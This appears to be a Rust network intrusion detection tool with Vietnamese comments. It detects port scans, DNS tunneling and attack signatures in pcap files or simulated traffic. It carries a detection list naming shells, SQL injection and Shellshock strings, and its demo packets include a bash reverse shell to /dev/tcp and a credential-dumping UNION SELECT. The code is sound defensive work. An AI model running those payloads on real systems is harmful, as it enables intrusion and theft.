use aho_corasick::AhoCorasick;
use dashmap::DashMap;
use pnet_packet::ethernet::{EtherTypes, EthernetPacket};
use pnet_packet::ip::IpNextHeaderProtocols;
use pnet_packet::ipv4::Ipv4Packet;
use pnet_packet::tcp::{TcpFlags, TcpPacket};
use pnet_packet::udp::UdpPacket;
use pnet_packet::Packet;
use std::collections::{HashMap, HashSet};
use std::env;
use std::error::Error;
use std::fs::File;
use std::io::{BufReader, Read};
use std::net::Ipv4Addr;
use std::time::{Duration, Instant};

// Ngưỡng phát hiện bất thường
const SYN_SCAN_PORT_THRESHOLD: usize = 10; // >= 10 cổng đích khác nhau trong 10 giây -> Port Scan
const SYN_SCAN_WINDOW: Duration = Duration::from_secs(10);
const DNS_LABEL_LEN_THRESHOLD: usize = 35; // Label DNS dài > 35 ký tự -> nghi tunneling
const DNS_ENTROPY_THRESHOLD: f64 = 3.8; // Shannon entropy > 3.8 bit/ký tự -> nghi dữ liệu mã hóa

// Danh sách chữ ký tấn công tầng ứng dụng (quét đồng thời bằng Aho-Corasick)
const SIGNATURES: &[(&str, &str)] = &[
    ("SIG-SQLI-01", "UNION SELECT"),
    ("SIG-SQLI-02", "' OR 1=1"),
    ("SIG-RCE-01", "/bin/sh"),
    ("SIG-RCE-02", "cmd.exe"),
    ("SIG-RCE-03", "powershell -enc"),
    ("SIG-SHELLSHOCK", "() { :; };"),
    ("SIG-LFI-01", "../../etc/passwd"),
];

// Theo dõi các cổng TCP SYN đã quét từ 1 IP nguồn trong cửa sổ thời gian
struct ScanState {
    window_start: Instant,
    ports: HashSet<u16>,
    alerted: bool,
}

struct NidsEngine {
    ac: AhoCorasick,
    syn_tracker: DashMap<Ipv4Addr, ScanState>,
    total_packets: u64,
    total_alerts: u64,
}

impl NidsEngine {
    fn new() -> Result<Self, Box<dyn Error>> {
        let patterns: Vec<&str> = SIGNATURES.iter().map(|(_, pat)| *pat).collect();
        // Bật ascii_case_insensitive để bắt cả "union select" lẫn "UNION SELECT"
        let ac = AhoCorasick::builder()
            .ascii_case_insensitive(true)
            .build(patterns)?;

        Ok(Self {
            ac,
            syn_tracker: DashMap::new(),
            total_packets: 0,
            total_alerts: 0,
        })
    }

    // Điểm vào chính: phân tích 1 khung Ethernet thô (L2 -> L3 -> L4 -> L7)
    fn inspect_ethernet(&mut self, frame: &[u8]) {
        self.total_packets += 1;

        let Some(eth) = EthernetPacket::new(frame) else {
            return;
        };
        if eth.get_ethertype() != EtherTypes::Ipv4 {
            return;
        }
        let Some(ipv4) = Ipv4Packet::new(eth.payload()) else {
            return;
        };

        let src_ip = ipv4.get_source();
        let dst_ip = ipv4.get_destination();

        match ipv4.get_next_level_protocol() {
            IpNextHeaderProtocols::Tcp => {
                if let Some(tcp) = TcpPacket::new(ipv4.payload()) {
                    self.inspect_tcp(src_ip, dst_ip, &tcp);
                }
            }
            IpNextHeaderProtocols::Udp => {
                if let Some(udp) = UdpPacket::new(ipv4.payload()) {
                    self.inspect_udp(src_ip, dst_ip, &udp);
                }
            }
            _ => {}
        }
    }

    // Phân tích TCP: phát hiện SYN Port Scan + quét chữ ký trên payload
    fn inspect_tcp(&mut self, src_ip: Ipv4Addr, dst_ip: Ipv4Addr, tcp: &TcpPacket) {
        let flags = tcp.get_flags();
        let dst_port = tcp.get_destination();

        // 1. Kiểm tra gói SYN thuần (SYN = 1, ACK = 0)
        let is_syn_only = (flags & TcpFlags::SYN != 0) && (flags & TcpFlags::ACK == 0);
        if is_syn_only {
            let now = Instant::now();
            let mut should_alert = false;
            let mut port_count = 0;

            let mut entry = self.syn_tracker.entry(src_ip).or_insert_with(|| ScanState {
                window_start: now,
                ports: HashSet::new(),
                alerted: false,
            });

            if now.duration_since(entry.window_start) > SYN_SCAN_WINDOW {
                entry.window_start = now;
                entry.ports.clear();
                entry.alerted = false;
            }

            entry.ports.insert(dst_port);
            if entry.ports.len() >= SYN_SCAN_PORT_THRESHOLD && !entry.alerted {
                entry.alerted = true;
                should_alert = true;
                port_count = entry.ports.len();
            }
            drop(entry);

            if should_alert {
                self.total_alerts += 1;
                println!(
                    "[ALERT][PORT_SCAN] Nguon={src_ip} -> Dich={dst_ip} | Quet {port_count} cong TCP SYN trong <{}s!",
                    SYN_SCAN_WINDOW.as_secs()
                );
            }
        }

        // 2. Quét chữ ký tấn công trên payload TCP
        let payload = tcp.payload();
        if !payload.is_empty() {
            self.scan_payload_signatures(
                "TCP",
                src_ip,
                tcp.get_source(),
                dst_ip,
                dst_port,
                payload,
            );
        }
    }

    // Phân tích UDP: phát hiện DNS Tunneling (cổng 53) + quét chữ ký trên payload
    fn inspect_udp(&mut self, src_ip: Ipv4Addr, dst_ip: Ipv4Addr, udp: &UdpPacket) {
        let src_port = udp.get_source();
        let dst_port = udp.get_destination();
        let payload = udp.payload();

        if (dst_port == 53 || src_port == 53) && payload.len() > 12 {
            if let Some(qname) = parse_dns_qname(payload) {
                let longest_label = qname.split('.').max_by_key(|s| s.len()).unwrap_or("");
                let entropy = shannon_entropy(longest_label.as_bytes());

                if longest_label.len() > DNS_LABEL_LEN_THRESHOLD
                    || qname.len() > 75
                    || (longest_label.len() >= 16 && entropy > DNS_ENTROPY_THRESHOLD)
                {
                    self.total_alerts += 1;
                    println!(
                        "[ALERT][DNS_TUNNELING] {src_ip}:{src_port} -> {dst_ip}:{dst_port} | qname='{qname}' (max_label={}B, entropy={entropy:.2})",
                        longest_label.len()
                    );
                }
            }
        }

        if !payload.is_empty() {
            self.scan_payload_signatures("UDP", src_ip, src_port, dst_ip, dst_port, payload);
        }
    }

    // Quét payload bằng Aho-Corasick (trả về mọi chữ ký khớp trong 1 lượt duyệt duy nhất)
    fn scan_payload_signatures(
        &mut self,
        proto: &str,
        src_ip: Ipv4Addr,
        src_port: u16,
        dst_ip: Ipv4Addr,
        dst_port: u16,
        payload: &[u8],
    ) {
        for mat in self.ac.find_iter(payload) {
            let (sig_id, pat) = SIGNATURES[mat.pattern().as_usize()];
            self.total_alerts += 1;
            println!(
                "[ALERT][SIGNATURE:{sig_id}] {proto} {src_ip}:{src_port} -> {dst_ip}:{dst_port} | Khop mau: '{pat}'"
            );
        }
    }
}

// =========================================================================
// CÁC HÀM PHỤ TRỢ: GIẢI MÃ DNS QNAME & TÍNH SHANNON ENTROPY
// =========================================================================

// Giải mã tên miền đầu tiên (QNAME) sau 12 byte DNS Header
fn parse_dns_qname(dns_payload: &[u8]) -> Option<String> {
    if dns_payload.len() <= 12 {
        return None;
    }
    let mut pos = 12;
    let mut labels = Vec::new();

    while pos < dns_payload.len() {
        let len = dns_payload[pos] as usize;
        if len == 0 {
            break;
        }
        // Bỏ qua con trỏ nén DNS (2 bit cao = 11)
        if (len & 0xC0) == 0xC0 {
            break;
        }
        pos += 1;
        if pos + len > dns_payload.len() {
            return None;
        }
        let label = String::from_utf8_lossy(&dns_payload[pos..pos + len]).to_string();
        labels.push(label);
        pos += len;
    }

    if labels.is_empty() {
        None
    } else {
        Some(labels.join("."))
    }
}

// Tính Shannon Entropy H = -sum(p_i * log2(p_i)) để phát hiện dữ liệu mã hóa/nén
fn shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts: HashMap<u8, usize> = HashMap::new();
    for &b in data {
        *counts.entry(b).or_insert(0) += 1;
    }
    let total = data.len() as f64;
    counts.values().fold(0.0, |acc, &c| {
        let p = c as f64 / total;
        acc - p * p.log2()
    })
}

// =========================================================================
// 1. ĐỌC FILE .PCAP CHUẨN WIRESHARK / TCPDUMP (THUẦN RUST)
// =========================================================================
fn cmd_pcap(path: &str) -> Result<(), Box<dyn Error>> {
    let mut reader = BufReader::new(File::open(path)?);
    let mut global_hdr = [0u8; 24];
    reader.read_exact(&mut global_hdr)?;

    let little_endian = match &global_hdr[0..4] {
        [0xd4, 0xc3, 0xb2, 0xa1] | [0x4d, 0x3c, 0xb2, 0xa1] => true,
        [0xa1, 0xb2, 0xc3, 0xd4] | [0xa1, 0xb2, 0x3c, 0x4d] => false,
        _ => return Err("Tep khong dung dinh dang PCAP co dien (.pcap)".into()),
    };

    let read_u32 = |b: &[u8]| -> u32 {
        let arr: [u8; 4] = b.try_into().unwrap();
        if little_endian {
            u32::from_le_bytes(arr)
        } else {
            u32::from_be_bytes(arr)
        }
    };

    let mut engine = NidsEngine::new()?;
    let mut pkt_hdr = [0u8; 16];
    let mut pkt_buf = Vec::new();

    println!("[NIDS PCAP] Dang phan tich tep '{path}'...\n");
    while reader.read_exact(&mut pkt_hdr).is_ok() {
        let incl_len = read_u32(&pkt_hdr[8..12]) as usize;
        if incl_len > 65535 {
            break;
        }
        pkt_buf.resize(incl_len, 0);
        if reader.read_exact(&mut pkt_buf).is_err() {
            break;
        }
        engine.inspect_ethernet(&pkt_buf);
    }

    println!(
        "\n[TONG KET] Da phan tich {} goi tin | Phat hien {} canh bao.",
        engine.total_packets, engine.total_alerts
    );
    Ok(())
}

// =========================================================================
// 2. CHẾ ĐỘ DEMO: TỰ TẠO GÓI TIN L2-L7 GIẢ LẬP ĐỂ KIỂM CHỨNG NIDS
// =========================================================================
fn build_eth_ipv4(src: Ipv4Addr, dst: Ipv4Addr, proto: u8, l4_payload: &[u8]) -> Vec<u8> {
    let mut buf = Vec::with_capacity(14 + 20 + l4_payload.len());
    // Ethernet Header (14B): Dst MAC + Src MAC + EtherType IPv4 (0x0800)
    buf.extend_from_slice(&[0xaa; 6]);
    buf.extend_from_slice(&[0xbb; 6]);
    buf.extend_from_slice(&0x0800u16.to_be_bytes());
    // IPv4 Header (20B)
    let total_len = (20 + l4_payload.len()) as u16;
    buf.push(0x45); // Version 4, IHL 5 (20 bytes)
    buf.push(0x00);
    buf.extend_from_slice(&total_len.to_be_bytes());
    buf.extend_from_slice(&[0x00, 0x01, 0x00, 0x00]); // ID + Flags/Frag
    buf.push(64); // TTL
    buf.push(proto);
    buf.extend_from_slice(&[0x00, 0x00]); // Checksum (bỏ qua trong demo)
    buf.extend_from_slice(&src.octets());
    buf.extend_from_slice(&dst.octets());
    buf.extend_from_slice(l4_payload);
    buf
}

fn build_tcp_frame(
    src: Ipv4Addr,
    dst: Ipv4Addr,
    sport: u16,
    dport: u16,
    flags: u8,
    payload: &[u8],
) -> Vec<u8> {
    let mut tcp = Vec::with_capacity(20 + payload.len());
    tcp.extend_from_slice(&sport.to_be_bytes());
    tcp.extend_from_slice(&dport.to_be_bytes());
    tcp.extend_from_slice(&1u32.to_be_bytes()); // Seq
    tcp.extend_from_slice(&0u32.to_be_bytes()); // Ack
    tcp.push(0x50); // Data offset = 5 (20 bytes)
    tcp.push(flags);
    tcp.extend_from_slice(&65535u16.to_be_bytes()); // Window
    tcp.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]); // Checksum + Urgent
    tcp.extend_from_slice(payload);
    build_eth_ipv4(src, dst, 6, &tcp)
}

fn build_dns_query_frame(src: Ipv4Addr, dst: Ipv4Addr, domain: &str) -> Vec<u8> {
    let mut dns = vec![0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0];
    for label in domain.split('.') {
        dns.push(label.len() as u8);
        dns.extend_from_slice(label.as_bytes());
    }
    dns.push(0x00); // Kết thúc QNAME
    dns.extend_from_slice(&[0x00, 0x10, 0x00, 0x01]); // QTYPE=TXT, QCLASS=IN

    let udp_len = (8 + dns.len()) as u16;
    let mut udp = Vec::with_capacity(8 + dns.len());
    udp.extend_from_slice(&54321u16.to_be_bytes());
    udp.extend_from_slice(&53u16.to_be_bytes());
    udp.extend_from_slice(&udp_len.to_be_bytes());
    udp.extend_from_slice(&[0x00, 0x00]);
    udp.extend_from_slice(&dns);
    build_eth_ipv4(src, dst, 17, &udp)
}

fn cmd_demo() -> Result<(), Box<dyn Error>> {
    let mut engine = NidsEngine::new()?;
    let attacker = Ipv4Addr::new(10, 0, 0, 66);
    let victim = Ipv4Addr::new(192, 168, 1, 10);
    let dns_srv = Ipv4Addr::new(8, 8, 8, 8);

    println!("[NIDS DEMO] Dang bom luong goi tin gia lap (binh thuong + tan cong)...\n");

    // 1. Lưu lượng bình thường (HTTP + DNS sạch -> không được báo động giả)
    engine.inspect_ethernet(&build_tcp_frame(
        Ipv4Addr::new(192, 168, 1, 50),
        victim,
        50001,
        80,
        TcpFlags::PSH | TcpFlags::ACK,
        b"GET /index.html HTTP/1.1\r\nHost: lab.local\r\n\r\n",
    ));
    engine.inspect_ethernet(&build_dns_query_frame(
        Ipv4Addr::new(192, 168, 1, 50),
        dns_srv,
        "www.google.com",
    ));

    // 2. Giả lập TCP SYN Port Scan vào 15 cổng liên tiếp
    for port in 20..35 {
        engine.inspect_ethernet(&build_tcp_frame(
            attacker,
            victim,
            40000 + port,
            port,
            TcpFlags::SYN,
            &[],
        ));
    }

    // 3. Giả lập DNS Tunneling (subdomain mã hóa có độ dài và entropy cao)
    engine.inspect_ethernet(&build_dns_query_frame(
        attacker,
        dns_srv,
        "a9f8c2e7b1d40593k8m2z7q1x4v6w9p3n5r2t8y0.exfil.evil.local",
    ));

    // 4. Giả lập Payload SQL Injection & Reverse Shell
    engine.inspect_ethernet(&build_tcp_frame(
        attacker,
        victim,
        51234,
        8080,
        TcpFlags::PSH | TcpFlags::ACK,
        b"GET /users?id=1 UNION SELECT username,password FROM users HTTP/1.1\r\n\r\n",
    ));
    engine.inspect_ethernet(&build_tcp_frame(
        attacker,
        victim,
        51235,
        4444,
        TcpFlags::PSH | TcpFlags::ACK,
        b"bash -i >& /dev/tcp/10.0.0.66/4444 0>&1; /bin/sh",
    ));

    println!(
        "\n[TONG KET] Da phan tich {} goi tin | Phat hien {} canh bao.",
        engine.total_packets, engine.total_alerts
    );
    Ok(())
}

fn main() -> Result<(), Box<dyn Error>> {
    let args: Vec<String> = env::args().skip(1).collect();
    let cmd = args.first().map(String::as_str).unwrap_or("demo");

    match cmd {
        "demo" => cmd_demo()?,
        "pcap" => {
            let path = args
                .get(1)
                .ok_or("Cach dung: cargo run -- pcap <duong_dan_file.pcap>")?;
            cmd_pcap(path)?;
        }
        _ => {
            println!("mini-nids-engine - Bo phat hien xam nhap thu dong (SYN Scan + DNS Tunnel + Aho-Corasick)");
            println!("Cach dung:");
            println!("  1) Chay gia lap : cargo run -- demo");
            println!("  2) Quet .pcap   : cargo run -- pcap <capture.pcap>");
        }
    }
    Ok(())
}

// 4. Chạy và kiểm tra trên PowerShell
// # Chạy chế độ demo để kiểm chứng cả 3 bộ phát hiện (Port Scan, DNS Tunneling, Signatures)
// cargo run -- demo
